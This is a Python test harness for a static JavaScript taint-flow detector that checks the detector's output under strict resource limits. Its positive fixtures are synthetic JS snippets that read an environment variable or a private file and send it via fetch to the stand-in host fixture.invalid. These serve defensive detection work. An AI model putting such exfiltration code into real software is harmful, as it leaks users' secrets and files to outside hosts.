"""Linux-only fixed self-authored JS fixture supervisor; never executes JS."""
import json
import os
from pathlib import Path
import random
import resource
import signal
import subprocess
import sys
import tempfile

ROOT = Path(__file__).resolve().parent
WORKER = ROOT / "target/release/spycanary-js-flow-fixture"
MAX_INPUT = 65536
AS_LIMIT = 128 * 1024 * 1024
CPU_LIMIT = 2
OUTPUT_LIMIT = 16384


def impose_limits():
    for kind, maximum in (
        (resource.RLIMIT_AS, AS_LIMIT),
        (resource.RLIMIT_CPU, CPU_LIMIT),
        (resource.RLIMIT_FSIZE, OUTPUT_LIMIT),
        (resource.RLIMIT_CORE, 0),
        (resource.RLIMIT_NOFILE, 16),
    ):
        resource.setrlimit(kind, (maximum, maximum))


def supervise(argv, data=b"", timeout=4):
    if sys.platform != "linux" or len(data) > MAX_INPUT + 1:
        raise RuntimeError("fixture limits unavailable")
    with tempfile.TemporaryFile() as out:
        try:
            proc = subprocess.run(argv, input=data, stdout=out, stderr=subprocess.DEVNULL,
                                  env={"PATH": "/usr/bin:/bin"}, preexec_fn=impose_limits,
                                  timeout=timeout, check=False)
        except subprocess.TimeoutExpired:
            return "wall_timeout", None, b""
        out.seek(0)
        raw = out.read(OUTPUT_LIMIT + 1)
    if len(raw) > OUTPUT_LIMIT:
        return "output_limit", proc.returncode, b""
    return "exited", proc.returncode, raw


def run_worker(data, expected_status):
    status, rc, raw = supervise([str(WORKER)], data)
    assert status == "exited" and rc == 0, ("worker unavailable", status, rc)
    doc = json.loads(raw)
    assert set(doc) == {"status", "leads"}
    assert doc["status"] == expected_status, ("unexpected result", doc["status"], expected_status)
    assert isinstance(doc["leads"], list)
    if expected_status != "candidate_flow":
        assert doc["leads"] == []
    for lead in doc["leads"]:
        assert set(lead) == {"source", "source_start", "source_end", "sink_start", "sink_end"}
        for k in ("source_start", "source_end", "sink_start", "sink_end"):
            assert type(lead[k]) is int and 0 <= lead[k] <= len(data)
        assert lead["source_start"] < lead["source_end"]
        assert lead["sink_start"] < lead["sink_end"]
    return doc


def python_child(code, timeout=4):
    # Trusted test snippets only; no executable subjects or user-provided code.
    return supervise([sys.executable, "-I", "-B", "-S", "-c", code], timeout=timeout)


def prove_supervisor():
    status, rc, raw = python_child("""
import mmap, resource
assert resource.getrlimit(resource.RLIMIT_AS) == (134217728, 134217728)
assert resource.getrlimit(resource.RLIMIT_CPU) == (2, 2)
assert resource.getrlimit(resource.RLIMIT_FSIZE) == (16384, 16384)
assert resource.getrlimit(resource.RLIMIT_CORE) == (0, 0)
try:
    mapping = mmap.mmap(-1, 268435456)
except (MemoryError, OSError):
    print("as-denied")
else:
    raise SystemExit(2)
""")
    assert (status, rc, raw.strip()) == ("exited", 0, b"as-denied")
    status, rc, _ = python_child("while True: pass", timeout=4)
    assert status == "exited" and rc in (-signal.SIGKILL, -signal.SIGXCPU)
    status, _, _ = python_child("import time; time.sleep(20)", timeout=0.25)
    assert status == "wall_timeout"
    status, rc, _ = python_child("import os; os.write(1, b'x'*32768); os.write(1, b'x'*32768)")
    assert status == "exited" and rc != 0
    print("fixture supervisor limits: AS refused; CPU killed; wall timeout killed; output bound enforced")


def main():
    prove_supervisor()
    # Fixed independently generated identifier substitutions; no marker or known hash.
    rng = random.Random(251)
    names = ["v" + str(rng.randrange(100000, 999999)) for _ in range(8)]
    cfg, transmit, source, alias, fs, read, result, sink = names
    assert len(set(names)) == len(names)
    env = f'import {{env as {cfg}}} from "node:process"; import {{fetch as {transmit}}} from "undici"; const {source}={cfg}.SETTING_X; const {alias}={source}; {transmit}("https://fixture.invalid/",{{method:"POST",body:{alias}}});'.encode()
    file = f'import * as {fs} from "node:fs"; import {{fetch as {sink}}} from "undici"; const {read}={fs}.readFileSync; const {result}={read}("/synthetic/private-data","utf8"); {sink}("https://fixture.invalid/",{{method:"PUT",body:{result}}});'.encode()

    for data, kind in ((env, "environment_read"), (file, "file_read_result")):
        doc = run_worker(data, "candidate_flow")
        assert len(doc["leads"]) == 1
        assert doc["leads"][0]["source"] == kind
        assert not any(name.encode() in json.dumps(doc).encode() for name in names)
    # Structural negative controls retain source reads but no body dependency.
    no_flow = env.replace(f"body:{alias}".encode(), b'body:"unrelated"')
    run_worker(no_flow, "no_lead_in_subset")
    comment = b'// import {env as e} from "node:process"; e.KEY; fetch("test")\nconst marker="decoy only";'
    run_worker(comment, "no_lead_in_subset")
    for bad in (
        env.replace(f"const {alias}={source}".encode(), f"let {alias}={source}".encode()),
        env.replace(b'from "undici"', b'from "unrecognized"'),
        env + f'const {alias}="shadow";'.encode(),
        env.replace(b'method:"POST"', b'method:"GET"'),
        env + b'function f() { return 1; }',
    ):
        doc = run_worker(bad, "unsupported_syntax")
        assert not doc["leads"]
    run_worker(b"const a = ;", "parse_error")
    run_worker(b"\xff", "parse_error")
    run_worker(b" " * (MAX_INPUT + 1), "resource_limit")
    run_worker(b'const a="x";' * 3000, "resource_limit")
    run_worker(b'const a=' + b'(' * 128 + b'"x"' + b')' * 128 + b';', "resource_limit")
    run_worker(b''.join(f'const v{i}="x";'.encode() for i in range(257)), "resource_limit")
    extra = b''.join(f'{transmit}("https://fixture.invalid/",{{method:"POST",body:{alias}}});'.encode() for _ in range(16))
    run_worker(env + extra, "resource_limit")

    direct = subprocess.run([str(WORKER)], input=env, capture_output=True, timeout=4, check=True)
    assert json.loads(direct.stdout) == {"status": "containment_unavailable", "leads": []}
    print("JS static fixture: 2 positive paths; 2 no-lead controls; unsupported/malformed/byte/node/depth/binding/lead bounds passed")


if __name__ == "__main__":
    main()
